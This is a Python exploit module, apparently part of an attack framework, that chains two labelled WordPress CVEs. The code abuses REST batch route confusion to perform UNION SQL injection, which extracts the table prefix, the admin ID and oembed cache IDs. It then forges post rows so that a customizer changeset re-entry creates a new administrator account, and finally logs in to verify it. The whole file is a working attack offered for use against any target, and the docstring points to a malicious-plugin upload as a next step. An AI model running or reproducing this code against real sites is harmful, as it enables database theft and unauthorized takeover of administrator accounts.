# function/cve_2026_63030.py
"""
CVE-2026-63030 + CVE-2026-60137 — WordPress REST API Batch Route Confusion
(SQLi) chained with Customizer Changeset Re-entry (Privilege Escalation).

Attack chain:
    1. CVE-2026-63030: POST /wp-json/batch/v1 with nested requests + a
       desync primer (`POST ///`) confuses the REST router. A crafted
       `author_exclude` param reaches the SQL layer as a UNION injection.
       UNION-based SQLi extracts: DB prefix, admin user ID, oembed cache IDs.
    2. CVE-2026-60137: forge wp_posts rows so a changeset points to a
       nav_menu_item whose object_id is an inner post whose parent is a
       re-entry post. The changeset re-entry then creates a new admin user
       via /wp/v2/users.
    3. Login as the new admin to verify.

Output: admin credentials (username / password / login URL), NOT a shell.
        This is privilege escalation, not RCE. A shell requires a second
        stage (e.g. upload a malicious plugin once logged in as admin).

Author of original PoC: HanJsXploit

Contract: exploit(target, **kwargs) -> dict
    success (bool)         -- admin user created + login verified
    rce     (bool)         -- always False (priv-esc, not RCE)
    details['data']        -- [{username, password, email, login_url, verified}]
    details['shell_url']   -- always None
"""

from __future__ import annotations

import hashlib
import json
import re
import secrets
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from dataclasses import dataclass, field
from http.cookiejar import CookieJar
from typing import Any, Dict, List, Optional, Tuple


# ─── constants ───

VULN_ID   = "CVE-2026-63030+CVE-2026-60137"
VULN_NAME = "WordPress REST Batch SQLi + Changeset Re-entry Privilege Escalation"
DEFAULT_TIMEOUT = 30.0

DESYNC_PRIMER = {"method": "POST", "path": "///"}
FAKE_ID_BASE = 1_800_000_000
POST_DATE = "2020-01-01 00:00:00"
EMBED_WIDTH = "500"
EMBED_HEIGHT = "750"
EMBED_ATTRS_SERIALIZED = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
UNION_MARKER_HEX = "776f726470726573733078"   # "wordpress0x"


# ─── internal helpers ───

class TargetError(Exception):
    pass


def _sql_hex(s: str) -> str:
    if not s:
        return "''"
    return "0x" + s.encode("utf-8").hex()


def _sql_post_row(
    row_id,
    content: str = "", title: str = "", status: str = "publish",
    slug: str = "", parent: int = 0, post_type: str = "post",
    author: int = 1,
) -> str:
    id_col = str(row_id)
    slug = slug or ("r" + secrets.token_hex(3))
    return "SELECT " + ",".join([
        id_col,
        str(author),
        "'%s'" % POST_DATE,
        "'%s'" % POST_DATE,
        _sql_hex(content),
        _sql_hex(title),
        "''",
        _sql_hex(status),
        "'closed'",
        "'closed'",
        "''",
        _sql_hex(slug),
        "''",
        "''",
        "'%s'" % POST_DATE,
        "'%s'" % POST_DATE,
        "''",
        str(parent),
        "''",
        "0",
        _sql_hex(post_type),
        "''",
        "0",
    ])


def _oembed_cache_key(url: str) -> str:
    payload = url + EMBED_ATTRS_SERIALIZED
    return hashlib.md5(payload.encode()).hexdigest()


@dataclass
class _Response:
    status: int
    body: str
    elapsed: float
    headers: Dict[str, str] = field(default_factory=dict)

    def json(self) -> Any:
        return json.loads(self.body)


# ─── HTTP client (urllib-based, mirrors the original PoC) ───

class _Client:
    def __init__(self, base_url: str, timeout: float = DEFAULT_TIMEOUT,
                 proxy: Optional[str] = None):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.request_count = 0
        self._batch_url: Optional[str] = None
        self._cookie_jar = CookieJar()
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers = [
            urllib.request.HTTPSHandler(context=ctx),
            urllib.request.HTTPCookieProcessor(self._cookie_jar),
        ]
        if proxy:
            handlers.append(urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy}))
        self._opener = urllib.request.build_opener(*handlers)
        self._opener.addheaders = [("User-Agent", "Mozilla/5.0 (compatible)")]

    @property
    def batch_url(self) -> str:
        if self._batch_url is None:
            self._batch_url = self._negotiate_batch_url()
        return self._batch_url

    def _negotiate_batch_url(self) -> str:
        pretty = self.base_url + "/wp-json/batch/v1"
        try:
            resp = self._send(pretty, method="POST",
                              data=b'{"requests":[]}',
                              headers={"Content-Type": "application/json"},
                              timeout=min(self.timeout, 10))
            if resp.status == 207:
                return pretty
        except Exception:
            pass
        return self.base_url + "/?rest_route=/batch/v1"

    def get(self, path: str) -> _Response:
        url = self.base_url + (path if path.startswith("/") else "/" + path)
        return self._send(url, method="GET")

    def batch(self, payload: dict, timeout: Optional[float] = None) -> _Response:
        return self._send(
            self.batch_url,
            method="POST",
            data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"},
            timeout=timeout or self.timeout,
        )

    def _send(self, url: str, method: str = "GET", data: bytes = None,
              headers: dict = None, timeout: float = None) -> _Response:
        req = urllib.request.Request(url, data=data, method=method)
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        self.request_count += 1
        start = time.monotonic()
        try:
            resp = self._opener.open(req, timeout=timeout or self.timeout)
            return _Response(resp.status, resp.read().decode("utf-8", "replace"),
                             time.monotonic() - start, dict(resp.headers))
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", "replace") if exc.fp else ""
            return _Response(exc.code, body, time.monotonic() - start,
                             dict(exc.headers) if exc.headers else {})
        except OSError as exc:
            raise TargetError("cannot reach %s: %s" % (url, exc))

    def login(self, username: str, password: str) -> bool:
        login_url = self.base_url + "/wp-login.php"
        data = urllib.parse.urlencode({
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": self.base_url + "/wp-admin/",
            "testcookie": "1",
        }).encode()
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        try:
            resp = self._send(login_url, method="POST", data=data,
                              headers=headers, timeout=15)
        except TargetError:
            return False
        location = ""
        for k, v in resp.headers.items():
            if k.lower() == "location":
                location = v
                break
        if resp.status in (301, 302) and "wp-admin" in location:
            return True
        if resp.status == 200 and ("dashboard" in resp.body.lower()
                                   or "wp-admin" in resp.body.lower()):
            return True
        for cookie in self._cookie_jar:
            if cookie.name == "wordpress_logged_in" and cookie.value:
                return True
        return False


# ─── desync + union extractor ───

class _Desync:
    def __init__(self, client: _Client):
        self.client = client

    def union_inject(self, rows: str, timeout: Optional[float] = None,
                     tail_requests: Optional[List[dict]] = None) -> _Response:
        sql_term = "\n-- " * 6
        sqli = "0) AND 1=0 UNION ALL %s%s" % (rows, sql_term)
        return self.client.batch(self._union_payload(sqli, tail_requests),
                                 timeout=timeout)

    def _union_payload(self, sqli: str,
                       tail_requests: Optional[List[dict]] = None) -> dict:
        encoded = urllib.parse.quote(sqli, safe="")
        inner = [
            DESYNC_PRIMER,
            {"method": "GET", "path": (
                "/wp/v2/widgets?author_exclude=%s&per_page=500&orderby=none"
                % encoded
            )},
            {"method": "GET", "path": "/wp/v2/posts"},
            {"method": "GET", "path": "/wp/v2/categories"},
        ]
        if tail_requests:
            inner.extend(tail_requests)
            inner.append({"method": "POST", "path": "/wp/v2/users", "body": {}})
        return {"requests": [
            DESYNC_PRIMER,
            {"method": "POST", "path": "/wp/v2/posts",
             "body": {"requests": inner}},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}


class _UnionExtractor:
    def __init__(self, desync: _Desync):
        self.desync = desync

    def available(self) -> bool:
        return self.extract("SELECT 'wp2shell_probe'") == "wp2shell_probe"

    def integer(self, query: str) -> int:
        val = self.extract(query)
        return int(val) if val and val.lstrip("-").isdigit() else 0

    def extract(self, query: str, max_length: int = 4096) -> Optional[str]:
        title_expr = "CONCAT(0x%s,HEX(CAST((%s) AS CHAR)))" % (
            UNION_MARKER_HEX, query,
        )
        row = self._forge_row(title=title_expr)
        resp = self.desync.union_inject(row)
        return self._decode_response(resp)

    def _forge_row(self, title: str = "''") -> str:
        return "SELECT " + ",".join([
            "99999999", "1", "'%s'" % POST_DATE, "'%s'" % POST_DATE, "''",
            title, "''", "'publish'", "'closed'", "'closed'", "''",
            _sql_hex("u" + secrets.token_hex(4)), "''", "''",
            "'%s'" % POST_DATE, "'%s'" % POST_DATE, "''", "0", "''",
            "0", "'post'", "''", "0",
        ])

    def _decode_response(self, resp: _Response) -> Optional[str]:
        marker = bytes.fromhex(UNION_MARKER_HEX).decode()
        idx = resp.body.find(marker)
        if idx < 0:
            return None
        after = resp.body[idx + len(marker):]
        hex_chars = []
        for ch in after:
            if ch in "0123456789abcdefABCDEF":
                hex_chars.append(ch)
            else:
                break
        if not hex_chars:
            return ""
        try:
            return bytes.fromhex("".join(hex_chars)).decode("utf-8", "replace")
        except ValueError:
            return None


# ─── discovery helpers ───

def _find_embed_url(client: _Client) -> Optional[str]:
    try:
        resp = client.get("/?rest_route=/wp/v2/posts&per_page=1&_fields=link")
        if resp.status == 200:
            posts = resp.json()
            if posts and isinstance(posts, list):
                return posts[0]["link"]
    except Exception:
        pass
    try:
        resp = client.get("/")
        if resp.status == 200:
            m = re.search(
                r'<link\s+rel=["\']canonical["\']\s+href=["\']([^"\']+)',
                resp.body,
            )
            if m:
                return m.group(1)
    except Exception:
        pass
    return client.base_url + "/?p=1"


def _discover_prefix(extractor: _UnionExtractor, default: str = "wp_") -> str:
    try:
        result = extractor.extract(
            "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES "
            "WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME LIKE '%usermeta' "
            "ORDER BY TABLE_NAME LIMIT 1",
            max_length=64,
        )
        if result and result.endswith("usermeta"):
            return result[:-8]
    except Exception:
        pass
    return default


def _discover_admin_id(extractor: _UnionExtractor, prefix: str) -> int:
    try:
        result = extractor.integer(
            "SELECT u.ID FROM %susers u "
            "INNER JOIN %susermeta m ON u.ID=m.user_id "
            "WHERE m.meta_key='%scapabilities' "
            "AND m.meta_value LIKE '%%administrator%%' "
            "ORDER BY u.ID LIMIT 1" % (prefix, prefix, prefix)
        )
        if result > 0:
            return result
    except Exception:
        pass
    return 1


# ─── poison graph ───

@dataclass
class _PoisonGraph:
    cache_post_ids: List[int]
    admin_id: int

    def __post_init__(self):
        base = FAKE_ID_BASE + secrets.randbelow(100_000_000)
        self.outer_id = base
        self.inner_id = base + 1
        self.changeset_id = self.cache_post_ids[0]
        self.oembed_id = self.cache_post_ids[1]
        self.navitem_id = self.cache_post_ids[2]
        self.reentry_id = self.cache_post_ids[3]

    def build_rows(self, changeset_json: str, embed_url: str) -> str:
        oembed_id_expr = (
            "IF((@_wp2s:=IFNULL(@_wp2s,0)+1)=1,%d,2000000000)"
            % self.oembed_id
        )
        embed_content = (
            '[embed width="%s" height="%s"]%s[/embed]'
            % (EMBED_WIDTH, EMBED_HEIGHT, embed_url)
        )
        rows = [
            _sql_post_row(0, content=embed_content, title="trigger", slug="trigger"),
            _sql_post_row(self.changeset_id, content=changeset_json,
                          title="changeset", status="future",
                          slug=str(uuid.uuid4()), parent=self.outer_id,
                          post_type="customize_changeset"),
            _sql_post_row(self.outer_id, title="outer", status="draft",
                          slug="outer", parent=self.changeset_id),
            _sql_post_row(oembed_id_expr, title="oembed", slug="oembed",
                          parent=self.changeset_id),
            _sql_post_row(self.navitem_id, title="navitem", slug="navitem",
                          post_type="nav_menu_item"),
            _sql_post_row(self.reentry_id, title="reentry", status="parse",
                          slug="reentry", parent=self.inner_id,
                          post_type="request"),
            _sql_post_row(self.inner_id, title="inner", status="draft",
                          slug="inner", parent=self.reentry_id),
        ]
        return " UNION ALL ".join(rows)


def _build_changeset(graph: _PoisonGraph) -> str:
    setting_key = "nav_menu_item[%d]" % graph.navitem_id
    data = {
        setting_key: {
            "value": {
                "object_id": graph.inner_id,
                "object": "post",
                "menu_item_parent": 0,
                "position": 1,
                "type": "post_type",
                "title": "",
                "url": "",
                "description": "",
                "attr_title": "",
                "target": "",
                "classes": "",
                "xfn": "",
                "status": "publish",
                "nav_menu_term_id": 0,
                "_invalid": False,
            },
            "type": "nav_menu_item",
            "user_id": graph.admin_id,
        }
    }
    return json.dumps(data, separators=(",", ":"))


# ─── exploiter ───

class _Exploiter:
    def __init__(self, client: _Client, prefix: str = "wp_"):
        self.client = client
        self.desync = _Desync(client)
        self.prefix = prefix

    def seed_oembed(self, embed_url: str, token: str) -> bool:
        urls = ["%s#%s%d" % (embed_url, token, i) for i in range(4)]
        content = "".join(
            '[embed width="%s" height="%s"]%s[/embed]'
            % (EMBED_WIDTH, EMBED_HEIGHT, u)
            for u in urls
        )
        row = _sql_post_row(0, content=content, title="seed", slug="seed")
        resp = self.desync.union_inject(row)
        # 400/404 here is *expected* — desync means the route is confused,
        # but the row may still have been written.
        return resp.status in (200, 207, 400, 404)

    def extract_cache_ids(self, embed_url: str, token: str,
                          extractor: _UnionExtractor) -> Optional[List[int]]:
        ids = []
        for i in range(4):
            url = "%s#%s%d" % (embed_url, token, i)
            key = _oembed_cache_key(url)
            expr = (
                "SELECT ID FROM %sposts "
                "WHERE post_type='oembed_cache' AND post_name='%s' LIMIT 1"
                % (self.prefix, key)
            )
            pid = extractor.integer(expr)
            if pid == 0:
                return None
            ids.append(pid)
        return ids

    def escalate(self, cache_post_ids, embed_url, token, admin_id,
                 username, password, email) -> Tuple[bool, Optional[_Response]]:
        graph = _PoisonGraph(cache_post_ids, admin_id)
        changeset_json = _build_changeset(graph)
        trigger_url = "%s#%s1" % (embed_url, token)
        union_rows = graph.build_rows(changeset_json, trigger_url)

        user_body = {
            "username": username,
            "password": password,
            "email": email,
            "roles": ["administrator"],
        }
        resp = self.desync.union_inject(
            union_rows,
            tail_requests=[{"method": "POST", "path": "/wp/v2/users",
                            "body": user_body}],
            timeout=self.client.timeout * 2,
        )
        return self._check_creation_response(resp), resp

    def _check_creation_response(self, resp: _Response) -> bool:
        try:
            data = resp.json()
        except Exception:
            return False
        if not isinstance(data, dict) or "responses" not in data:
            return False
        outer = data["responses"]
        if len(outer) <= 1:
            return False
        inner_body = outer[1].get("body") if isinstance(outer[1], dict) else None
        if not isinstance(inner_body, dict) or "responses" not in inner_body:
            return False
        for r in inner_body["responses"]:
            if not isinstance(r, dict):
                continue
            if r.get("status") == 201:
                return True
            # some WP versions return 200 with an "id" in the body
            body = r.get("body")
            if r.get("status") == 200 and isinstance(body, dict) and body.get("id"):
                return True
        return False


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True,
            timeout=DEFAULT_TIMEOUT, proxy=None, verify_login=True,
            **kwargs):
    """
    Run CVE-2026-63030 + CVE-2026-60137 against a single target.

    Args:
        target:       host or URL
        debug:        verbose logging
        cleanup:      no-op (this attack creates a user, not a shell)
        timeout:      per-request timeout (seconds)
        proxy:        optional proxy URL
        verify_login: log in as the new admin to verify (default True)

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
        - success : admin user created AND login verified (if verify_login)
        - rce     : always False (this is privilege escalation, not RCE)
        - details['data'] : list of credential dicts
        - details['shell_url'] : always None
    """
    base = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False,
                                  "data": []},
        "error": None,
    }
    if not target:
        base["error"] = "invalid target"
        return base

    url = target.strip().rstrip("/")
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    details = {"target": url, "shell_url": None, "uploaded": False,
               "data": [], "prefix": None, "admin_id": None,
               "batch_url": None, "requests": 0}
    error = None
    try:
        client = _Client(url, timeout=timeout, proxy=proxy)
        details["batch_url"] = client.batch_url

        resp = client.batch({"requests": []})
        if resp.status != 207:
            error = "batch endpoint not available (http %d)" % resp.status
            raise RuntimeError(error)

        desync = _Desync(client)
        extractor = _UnionExtractor(desync)
        if not extractor.available():
            error = "UNION SQLi not available (desync probe failed)"
            raise RuntimeError(error)
        if debug:
            print("  [sqli] union probe OK")

        prefix = _discover_prefix(extractor, "wp_")
        details["prefix"] = prefix
        admin_id = _discover_admin_id(extractor, prefix)
        details["admin_id"] = admin_id
        if debug:
            print("  [db] prefix=%s admin_id=%d" % (prefix, admin_id))

        embed_url = _find_embed_url(client)
        if not embed_url:
            error = "cannot find embeddable post URL"
            raise RuntimeError(error)

        token = secrets.token_hex(6)
        exploiter = _Exploiter(client, prefix=prefix)
        if not exploiter.seed_oembed(embed_url, token):
            error = "oembed seed failed"
            raise RuntimeError(error)
        if debug:
            print("  [oembed] seeded with token %s" % token)

        time.sleep(0.5)
        cache_ids = exploiter.extract_cache_ids(embed_url, token, extractor)
        if not cache_ids:
            error = "could not extract oembed cache IDs (SQLi blocked?)"
            raise RuntimeError(error)
        if debug:
            print("  [cache] ids=%s" % cache_ids)

        username = "wp_admin_" + secrets.token_hex(3)
        password = secrets.token_urlsafe(16)
        email = "%s@local.host" % username

        created, _ = exploiter.escalate(cache_ids, embed_url, token, admin_id,
                                        username, password, email)
        if not created:
            error = "user creation response did not report 201/created"
            raise RuntimeError(error)
        if debug:
            print("  [user] creation response OK")

        verified = False
        if verify_login:
            time.sleep(1)
            verified = client.login(username, password)
            if not verified:
                error = "user created but login failed (may be false positive)"
                if debug:
                    print("  [login] FAILED for %s" % username)

        login_url = url + "/wp-login.php"
        details["data"].append({
            "username": username,
            "password": password,
            "email": email,
            "login_url": login_url,
            "verified": verified,
        })
        details["requests"] = client.request_count

        if verify_login and not verified:
            # not a hard success — we created but couldn't verify
            raise RuntimeError(error)

        success = True
        summary = ("admin created: %s:%s (%s) @ %s"
                   % (username, password,
                      "verified" if verified else "unverified", login_url))
        return {
            "success": True, "rce": False,
            "target": url, "vuln": VULN_ID,
            "output": summary,
            "details": details,
            "error": None,
        }

    except TargetError as e:
        error = str(e)
    except RuntimeError as e:
        error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e

    details["data"] = []
    return {
        "success": False, "rce": False,
        "target": url, "vuln": VULN_ID,
        "output": error or "not vulnerable",
        "details": details,
        "error": error,
    }